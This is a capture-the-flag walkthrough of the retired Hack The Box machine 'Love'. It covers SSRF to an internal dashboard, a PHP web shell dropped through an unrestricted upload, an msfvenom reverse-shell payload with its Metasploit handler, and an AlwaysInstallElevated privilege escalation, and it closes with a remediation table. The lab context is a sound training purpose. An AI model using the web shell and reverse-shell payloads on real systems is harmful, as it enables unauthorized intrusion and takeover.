# HackTheBox — Love

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows 10
**Target IP:** 10.10.10.239 *(HTB-assigned, changes per instance)*
**Hostnames:** `love.htb`, `staging.love.htb`
**Skills:** Virtual host discovery, Server-Side Request Forgery (SSRF), unrestricted file upload → RCE, `AlwaysInstallElevated` privilege escalation

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values have been redacted below — only the method is shown.

## Summary

Love is an easy-rated Windows 10 machine running a "Voting System" PHP web application. A separate staging subdomain hosts a "Free File Scanner" tool that is vulnerable to Server-Side Request Forgery, which is abused to reach an internal-only admin dashboard on `localhost:5000` and leak the voting system's admin credentials. With admin access, the profile picture upload feature accepts arbitrary file types, allowing a PHP web shell (and subsequently a binary payload) to be dropped and executed. Root is obtained by abusing a misconfigured `AlwaysInstallElevated` Windows policy, which permits any user to install (and therefore execute) MSI packages with `NT AUTHORITY\SYSTEM` privileges.

## Enumeration

### Nmap

```
80/tcp    open  http         Apache httpd 2.4.46 (Win64) ("Voting System using PHP")
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
443/tcp   open  ssl/http     Apache httpd 2.4.46
445/tcp   open  microsoft-ds Windows 10 Pro 19042
3306/tcp  open  mysql
5000/tcp  open  http         Apache httpd 2.4.46
5040/tcp  open  unknown
5985/tcp  open  http         (WinRM)
5986/tcp  open  ssl/http     (WinRM over TLS)
```

The TLS certificate on port 443 disclosed an additional hostname, **`staging.love.htb`**, added to `/etc/hosts`.

### Virtual Host Discovery

Port 80 hosted a login page for a "Voting System using PHP" application. `staging.love.htb`, however, hosted a different application entirely — a **"Free File Scanner"** demo tool, which allows submitting a URL for the tool to fetch and scan.

## Initial Access

### Server-Side Request Forgery (SSRF)

The file scanner's "scan a URL" feature fetches attacker-supplied URLs server-side. Submitting an internal-only address:

```
http://127.0.0.1:5000
```

caused the scanner to fetch and display the contents of an **internal admin dashboard** that was not otherwise reachable from outside the host — a classic SSRF primitive, using the vulnerable server itself as a pivot to reach services bound to its own loopback interface. The fetched content revealed admin credentials for the Voting System application:

```
admin : [REDACTED]
```

### Unrestricted File Upload → RCE

Logging into the Voting System's admin panel with these credentials exposed a profile picture upload feature. Testing it revealed the application did not validate file content or restrict extensions to actual image types — a PHP web shell could be uploaded directly as a "photo":

```php
<?php system($_REQUEST['cmd']); ?>
```

Uploading this (saved as `simple-backdoor.php`, intercepted and submitted as the profile photo) placed it in a predictable, web-accessible location:

```
http://10.10.10.239/images/simple-backdoor.php?cmd=dir
```

Confirming command execution, a Meterpreter payload was generated and uploaded the same way:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<attacker-ip> LPORT=9001 -f exe -o image.exe
```

A Metasploit handler was started:

```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST <attacker-ip>
set LPORT 9001
run
```

The payload was executed through the web shell:

```
http://10.10.10.239/images/simple-backdoor.php?cmd=image.exe
```

This returned a Meterpreter session as **`Phoebe`**. `user.txt` was retrieved from `C:\Users\Phoebe\Desktop\user.txt`.

## Privilege Escalation

### `AlwaysInstallElevated`

Enumeration (e.g. with WinPEAS, or manually checking the relevant registry values) revealed that both the machine-wide and per-user `AlwaysInstallElevated` policy keys were enabled:

```
HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
```

When **both** of these registry values are set to `1`, the Windows Installer service will install **any** `.msi` package with elevated (`NT AUTHORITY\SYSTEM`) privileges, regardless of the invoking user's actual permissions — effectively allowing any local user to run arbitrary code as SYSTEM simply by installing a malicious MSI.

### Exploitation

Metasploit includes a ready-made module that automates generating and installing a malicious MSI via this misconfiguration:

```
use exploit/windows/local/always_install_elevated
set SESSION <meterpreter-session-id>
set LHOST <attacker-ip>
set LPORT <listener-port>
run
```

This generated a malicious MSI, uploaded it to the target, and triggered its installation, returning a new Meterpreter session running as **`NT AUTHORITY\SYSTEM`**.

`root.txt` was retrieved from `C:\Users\Administrator\Desktop\root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| SSRF in the File Scanner tool | The "scan URL" feature fetched arbitrary attacker-supplied URLs server-side, including internal/loopback-only addresses | Validate and restrict outbound URLs to an allow-list; block requests targeting private/loopback address ranges from server-side fetch functionality |
| Internal admin dashboard reachable from loopback only, no auth | A sensitive admin dashboard assumed loopback-only binding was sufficient protection, with no authentication of its own | Loopback binding is not an access control — require authentication for all administrative interfaces regardless of network exposure |
| Unrestricted file upload | The profile picture upload feature accepted and executed arbitrary file types, including PHP scripts | Validate uploaded file content (not just extension/MIME type); store uploads outside the web root, or disable script execution in upload directories |
| `AlwaysInstallElevated` enabled | Both registry policy values were set to allow any user to install MSI packages as SYSTEM | Disable `AlwaysInstallElevated` (set both registry values to `0`, or remove the policy) unless there is a specific, well-understood operational need for it |

## Tools Used

- `nmap` — port/service scanning
- Web browser / Burp Suite — SSRF testing and file upload exploitation
- `msfvenom` — payload generation
- Metasploit (`multi/handler`, `exploit/windows/local/always_install_elevated`) — reverse shell handling and privilege escalation
- WinPEAS — Windows privilege escalation enumeration
